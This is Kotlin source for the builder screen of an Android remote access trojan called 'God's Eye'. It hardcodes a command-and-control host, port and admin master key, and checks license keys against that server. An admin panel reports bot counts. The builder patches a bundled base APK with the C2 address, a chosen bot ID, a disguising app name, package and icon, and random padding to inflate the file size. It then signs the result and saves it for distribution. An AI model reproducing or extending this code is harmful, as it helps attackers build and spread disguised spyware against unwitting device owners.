
package com.godseye.generator

import android.app.Activity
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.Color
import android.graphics.Typeface
import android.graphics.drawable.BitmapDrawable
import android.graphics.drawable.GradientDrawable
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.provider.Settings
import android.text.InputType
import android.view.Gravity
import android.view.ViewGroup
import android.widget.*
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream
import java.io.RandomAccessFile
import java.net.HttpURLConnection
import java.net.URL

class BuilderActivity : Activity() {

    private val C2_HOST    = "godseye.spcfy.eu"
    private val C2_PORT    = 26720
    private val MASTER_KEY = "GODSEYE-ADMIN-2026"

    private lateinit var botF:      EditText
    private lateinit var nameF:     EditText
    private lateinit var pkgF:      EditText
    private lateinit var sizeF:     EditText
    private lateinit var iconBtn:   Button
    private lateinit var iconLabel: TextView
    private lateinit var status:    TextView
    private var iconFile: File? = null
    private val PICK_ICON = 0xE1

    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        try {
            val icon = packageManager.getApplicationIcon(packageName)
            if (icon is BitmapDrawable) {
                val f = File(cacheDir, "default_icon.png")
                FileOutputStream(f).use { icon.bitmap.compress(Bitmap.CompressFormat.PNG, 100, it) }
                iconFile = f
            }
        } catch (_: Throwable) {}

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            if (!Environment.isExternalStorageManager()) { showPermissionScreen(); return }
        }
        showActivationScreen()
    }

    // ── Helpers ───────────────────────────────────────────────────────────

    private fun dp(v: Int): Int = (v * resources.displayMetrics.density).toInt()

    private fun bgGradient(): GradientDrawable = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE; cornerRadius = dp(12).toFloat()
        setColor(Color.parseColor("#0a0e07")); setStroke(dp(1), Color.parseColor("#1c3a1c"))
    }
    private fun bgButton(): GradientDrawable = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE; cornerRadius = dp(8).toFloat()
        setColor(Color.parseColor("#00ff41"))
    }
    private fun bgOutline(): GradientDrawable = GradientDrawable().apply {
        shape = GradientDrawable.RECTANGLE; cornerRadius = dp(8).toFloat()
        setColor(Color.TRANSPARENT); setStroke(dp(1), Color.parseColor("#00ff41"))
    }
    private fun styleInput(et: EditText) {
        et.typeface = Typeface.MONOSPACE; et.setTextColor(Color.parseColor("#00ff41"))
        et.setHintTextColor(Color.parseColor("#2a5a2a"))
        et.setBackgroundColor(Color.parseColor("#101810"))
        et.setPadding(dp(16), dp(16), dp(16), dp(16)); et.textSize = 14f
    }

    // ── Permission screen ─────────────────────────────────────────────────

    private fun showPermissionScreen() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgGradient()
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                addRule(RelativeLayout.CENTER_IN_PARENT); setMargins(dp(20), 0, dp(20), 0)
            }
        }
        card.addView(TextView(this).apply {
            text = "PERMISSION REQUIRED"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#ff0041")); textSize = 18f
            gravity = Gravity.CENTER; setPadding(0, 0, 0, dp(20))
        })
        card.addView(TextView(this).apply {
            text = "God's Eye needs 'All files access' to save generated APKs to your Downloads folder."
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#7aff9a"))
            textSize = 12f; gravity = Gravity.CENTER; setPadding(0, 0, 0, dp(20))
        })
        val btn = Button(this).apply {
            text = "GRANT PERMISSION"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bgButton()
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(50))
        }
        card.addView(btn); root.addView(card); setContentView(root)
        btn.setOnClickListener {
            startActivity(Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                .apply { data = Uri.parse("package:$packageName") })
            finish()
        }
    }

    // ── Activation screen ─────────────────────────────────────────────────

    private fun showActivationScreen() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgGradient()
            setPadding(dp(30), dp(40), dp(30), dp(40)); gravity = Gravity.CENTER_HORIZONTAL
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                addRule(RelativeLayout.CENTER_IN_PARENT); setMargins(dp(30), 0, dp(30), 0)
            }
        }
        card.addView(TextView(this).apply {
            text = "GOD'S EYE"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); textSize = 24f
            letterSpacing = 0.2f; gravity = Gravity.CENTER; setPadding(0, 0, 0, dp(5))
        })
        card.addView(TextView(this).apply {
            text = "ACTIVATION REQUIRED"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#2a5a2a")); textSize = 12f
            gravity = Gravity.CENTER; setPadding(0, 0, 0, dp(30))
        })
        val keyInput = EditText(this).apply {
            hint = "Activation Key"; styleInput(this)
            inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                bottomMargin = dp(20)
            }
        }
        val activateBtn = Button(this).apply {
            text = "ACTIVATE"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bgButton()
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)).apply { bottomMargin = dp(10) }
        }
        val statusText = TextView(this).apply {
            text = ""; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#ff0041")); textSize = 12f; gravity = Gravity.CENTER
        }
        card.addView(keyInput); card.addView(activateBtn); card.addView(statusText)
        root.addView(card); setContentView(root)

        activateBtn.setOnClickListener {
            val key = keyInput.text.toString().trim()
            if (key.isBlank()) { statusText.text = "[!] key required"; return@setOnClickListener }
            statusText.setTextColor(Color.parseColor("#7aff9a")); statusText.text = "[*] verifying..."
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/generator/verify")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"key":"$key"}""".toByteArray()) }
                    if (conn.responseCode == 200) {
                        val resp = conn.inputStream.bufferedReader().readText()
                        val isAdmin = JSONObject(resp).optBoolean("admin", false)
                        runOnUiThread {
                            if (isAdmin || key == MASTER_KEY) showAdminPanel()
                            else showBuilderScreen()
                        }
                    } else {
                        runOnUiThread {
                            statusText.setTextColor(Color.parseColor("#ff0041"))
                            statusText.text = "[!] invalid activation key"
                        }
                    }
                } catch (e: Exception) {
                    runOnUiThread {
                        statusText.setTextColor(Color.parseColor("#ff0041"))
                        statusText.text = "[!] connection failed"
                    }
                }
            }.start()
        }
    }

    // ── Admin panel ───────────────────────────────────────────────────────

    private fun showAdminPanel() {
        val root = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgGradient()
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                addRule(RelativeLayout.CENTER_IN_PARENT); setMargins(dp(20), 0, dp(20), 0)
            }
        }
        card.addView(TextView(this).apply {
            text = "ADMIN CONSOLE"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#ff0041")); textSize = 18f
            letterSpacing = 0.1f; gravity = Gravity.CENTER; setPadding(0, 0, 0, dp(20))
        })
        val statsText = TextView(this).apply {
            text = "Loading stats..."; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); textSize = 12f; setPadding(0, 0, 0, dp(20))
        }
        val genKeyBtn = Button(this).apply {
            text = "GENERATE NEW KEY"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bgButton()
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)).apply { bottomMargin = dp(15) }
        }
        val resultText = TextView(this).apply {
            text = ""; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a")); textSize = 14f
            gravity = Gravity.CENTER; setPadding(0, dp(10), 0, dp(10))
        }
        val backBtn = Button(this).apply {
            text = "BACK TO LOGIN"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); background = bgOutline()
            layoutParams = LinearLayout.LayoutParams(ViewGroup.LayoutParams.MATCH_PARENT, dp(44))
        }
        card.addView(statsText); card.addView(genKeyBtn); card.addView(resultText); card.addView(backBtn)
        root.addView(card); setContentView(root)

        fun loadStats() {
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/stats?master_key=$MASTER_KEY")
                        .openConnection() as HttpURLConnection
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    val resp = conn.inputStream.bufferedReader().readText()
                    val j = JSONObject(resp)
                    runOnUiThread {
                        statsText.text = "Total Keys: ${j.optInt("total_keys")}\n" +
                            "Active Keys: ${j.optInt("active_keys")}\n\n" +
                            "Total Bots: ${j.optInt("total_bots")}\n" +
                            "Online Bots: ${j.optInt("online_bots")}"
                    }
                } catch (_: Throwable) { runOnUiThread { statsText.text = "Failed to load stats" } }
            }.start()
        }
        loadStats()

        genKeyBtn.setOnClickListener {
            genKeyBtn.text = "GENERATING..."
            Thread {
                try {
                    val conn = URL("http://$C2_HOST:$C2_PORT/api/admin/generate_key")
                        .openConnection() as HttpURLConnection
                    conn.requestMethod = "POST"; conn.doOutput = true
                    conn.connectTimeout = 8_000; conn.readTimeout = 8_000
                    conn.setRequestProperty("content-type", "application/json")
                    conn.outputStream.use { it.write("""{"master_key":"$MASTER_KEY"}""".toByteArray()) }
                    val newKey = JSONObject(conn.inputStream.bufferedReader().readText()).optString("key")
                    runOnUiThread {
                        resultText.text = "NEW KEY:\n$newKey"
                        genKeyBtn.text = "GENERATE NEW KEY"; loadStats()
                    }
                } catch (_: Throwable) {
                    runOnUiThread { resultText.text = "[!] failed"; genKeyBtn.text = "GENERATE NEW KEY" }
                }
            }.start()
        }
        backBtn.setOnClickListener { showActivationScreen() }
    }

    // ── Builder screen ────────────────────────────────────────────────────

    private fun showBuilderScreen() {
        val root   = RelativeLayout(this).apply { setBackgroundColor(Color.parseColor("#050805")) }
        val scroll = ScrollView(this).apply {
            layoutParams = RelativeLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.MATCH_PARENT)
        }
        val card = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL; background = bgGradient()
            setPadding(dp(25), dp(25), dp(25), dp(25))
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT).apply {
                setMargins(dp(20), dp(20), dp(20), dp(20))
            }
        }

        fun label(s: String) = TextView(this).apply {
            text = s; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#00ff41")); textSize = 10f
            setPadding(0, dp(15), 0, dp(4))
        }
        fun field(hint: String, def: String = "") = EditText(this).apply {
            this.hint = hint; setText(def); styleInput(this)
        }

        card.addView(TextView(this).apply {
            text = "BUILDER"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); textSize = 18f
            letterSpacing = 0.1f; setPadding(0, 0, 0, dp(15))
        })

        card.addView(label("BOT ID"))
        botF = field("Bot ID (blank = auto)")
        card.addView(botF)

        card.addView(label("APP NAME / PACKAGE"))
        val row2 = LinearLayout(this).apply { orientation = LinearLayout.HORIZONTAL }
        nameF = field("APK Name", "GodsEye").apply {
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1f)
                .apply { rightMargin = dp(8) }
        }
        pkgF = field("Package", "com.godseye.rat").apply {
            layoutParams = LinearLayout.LayoutParams(0, ViewGroup.LayoutParams.WRAP_CONTENT, 1.5f)
        }
        row2.addView(nameF); row2.addView(pkgF); card.addView(row2)

        // ── Size padding field ─────────────────────────────────────────
        card.addView(label("TARGET APK SIZE MB  (0 = no padding)"))
        sizeF = field("0", "0").apply {
            inputType = InputType.TYPE_CLASS_NUMBER
        }
        card.addView(sizeF)

        // ── Icon picker ────────────────────────────────────────────────
        card.addView(label("APP ICON"))
        iconBtn = Button(this).apply {
            text = "◈ SELECT ICON"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#00ff41")); background = bgOutline()
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(44)).apply { topMargin = dp(5) }
        }
        iconLabel = TextView(this).apply {
            text = if (iconFile != null) "[+] using default icon" else "[no icon]"
            typeface = Typeface.MONOSPACE; setTextColor(Color.parseColor("#2a5a2a"))
            textSize = 10f; gravity = Gravity.CENTER; setPadding(0, dp(6), 0, 0)
        }
        card.addView(iconBtn); card.addView(iconLabel)

        // ── Generate button ────────────────────────────────────────────
        val genBtn = Button(this).apply {
            text = "▶ GENERATE APK"; typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.parseColor("#050805")); background = bgButton()
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(50)).apply { topMargin = dp(20) }
        }
        status = TextView(this).apply {
            text = "[idle]"; typeface = Typeface.MONOSPACE
            setTextColor(Color.parseColor("#7aff9a")); textSize = 11f
            gravity = Gravity.CENTER; setPadding(0, dp(10), 0, 0)
        }
        card.addView(genBtn); card.addView(status)
        scroll.addView(card); root.addView(scroll); setContentView(root)

        iconBtn.setOnClickListener {
            startActivityForResult(
                Intent(Intent.ACTION_GET_CONTENT).apply { type = "image/*" }, PICK_ICON)
        }

        genBtn.setOnClickListener {
            val bot    = botF.text.toString().trim().ifBlank { "bot-" + System.currentTimeMillis() }
            val name   = nameF.text.toString().trim().ifBlank { "GodsEye" }
            val pkg    = pkgF.text.toString().trim().ifBlank { "com.godseye.rat" }
            val sizeMb = sizeF.text.toString().toLongOrNull()?.coerceIn(0L, 499L) ?: 0L

            status.setTextColor(Color.parseColor("#7aff9a")); status.text = "[*] generating…"
            genBtn.isEnabled = false

            Thread {
                try {
                    val genId   = Identity.genId(this)
                    val genTok  = Identity.genToken(this)
                    val tokHash = Identity.sha256(genTok + "pwd")

                    register(C2_HOST, C2_PORT, genId, genTok, "pwd")

                    val iconSet = iconFile?.let {
                        try { IconForge.renderSet(this, it) }
                        catch (_: Throwable) { emptyMap() }
                    } ?: emptyMap()

                    log("[1/4] Loading base.apk…")
                    val base = assets.open("base.apk").readBytes()
                    log("      Loaded: ${base.size / 1024} KB")

                    log("[2/4] Patching…")
                    val spec = PatchSpec(
                        c2Host    = C2_HOST,
                        c2Port    = C2_PORT,
                        botId     = bot,
                        genId     = genId,
                        tokenHash = tokHash,
                        appLabel  = name,
                        pkgName   = pkg,
                        scheme    = "ws",
                        iconSet   = iconSet
                    )
                    val patched = ApkPatcher.patch(base, spec, cacheDir)
                    log("      Patched: ${patched.size / 1024} KB")

                    // ── Size padding — written directly to file, no RAM allocation ──
                    val unsigned = File(cacheDir, "unsigned.apk")
                    FileOutputStream(unsigned).use { it.write(patched) }

                    if (sizeMb > 0) {
                        val targetBytes = sizeMb * 1024L * 1024L
                        val current     = unsigned.length()
                        if (current < targetBytes) {
                            log("[PAD] Writing ${sizeMb}MB padding to file…")
                            val needed = targetBytes - current
                            RandomAccessFile(unsigned, "rw").use { raf ->
                                raf.seek(current)
                                // Write in 1MB chunks — never allocates more than 1MB at once
                                val chunkSize = 1024 * 1024
                                val chunk     = ByteArray(chunkSize)
                                var written   = 0L
                                var state     = System.nanoTime() or 1L
                                while (written < needed) {
                                    // Fill chunk with XorShift pseudo-random bytes
                                    for (i in chunk.indices) {
                                        state = state xor (state shl 13)
                                        state = state xor (state ushr 7)
                                        state = state xor (state shl 17)
                                        chunk[i] = (state and 0xFF).toByte()
                                    }
                                    val toWrite = minOf(chunkSize.toLong(), needed - written).toInt()
                                    raf.write(chunk, 0, toWrite)
                                    written += toWrite
                                }
                            }
                            log("      Padded: ${unsigned.length() / 1024 / 1024}MB")
                        }
                    }

                    log("[3/4] Signing…")
                    val signed = File(cacheDir, "signed.apk").apply { delete() }
                    val ok     = try { Signer.sign(this, unsigned, signed) } catch (_: Throwable) { false }

                    val finalApk = if (ok && signed.exists() && signed.length() > 0) {
                        log("      Signed: ${signed.length() / 1024} KB")
                        signed
                    } else {
                        log("      Sign failed — saving unsigned (will install with adb -r or unknown sources)")
                        unsigned
                    }

                    log("[4/4] Saving to Downloads…")
                    val dl = File(
                        Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DOWNLOADS),
                        "$name.apk"
                    )
                    // Stream copy — no full file in RAM
                    finalApk.inputStream().use { inp ->
                        FileOutputStream(dl).use { out -> inp.copyTo(out, bufferSize = 1024 * 512) }
                    }

                    runOnUiThread {
                        status.setTextColor(Color.parseColor("#00ff41"))
                        status.text = "[+] SUCCESS\n${dl.absolutePath}\n${dl.length() / 1024 / 1024}MB"
                        genBtn.isEnabled = true
                    }
                } catch (t: Throwable) {
                    runOnUiThread {
                        status.setTextColor(Color.parseColor("#ff0041"))
                        status.text = "[!] fail: ${t.message}"
                        genBtn.isEnabled = true
                    }
                }
            }.start()
        }
    }

    private fun log(msg: String) = runOnUiThread {
        status.text = "${status.text}\n$msg"
    }

    override fun onActivityResult(req: Int, res: Int, data: Intent?) {
        super.onActivityResult(req, res, data)
        if (req == PICK_ICON && res == RESULT_OK) {
            data?.data?.let { uri: Uri ->
                try {
                    val f = File(cacheDir, "icon.png")
                    contentResolver.openInputStream(uri)?.use { i ->
                        FileOutputStream(f).use { o -> i.copyTo(o) }
                    }
                    iconFile = f; iconLabel.text = "[+] icon loaded"
                } catch (t: Throwable) { iconLabel.text = "[!] icon fail: ${t.message}" }
            }
        }
    }

    private fun register(host: String, port: Int, genId: String, token: String, pwd: String) {
        try {
            val conn = URL("http://$host:$port/api/generator/register")
                .openConnection() as HttpURLConnection
            conn.requestMethod = "POST"; conn.doOutput = true
            conn.connectTimeout = 8_000; conn.readTimeout = 8_000
            conn.setRequestProperty("content-type", "application/json")
            conn.outputStream.use {
                it.write("""{"gen_id":"$genId","token":"$token","pwd":"$pwd"}""".toByteArray())
            }
            conn.responseCode
        } catch (_: Throwable) {}
    }
}
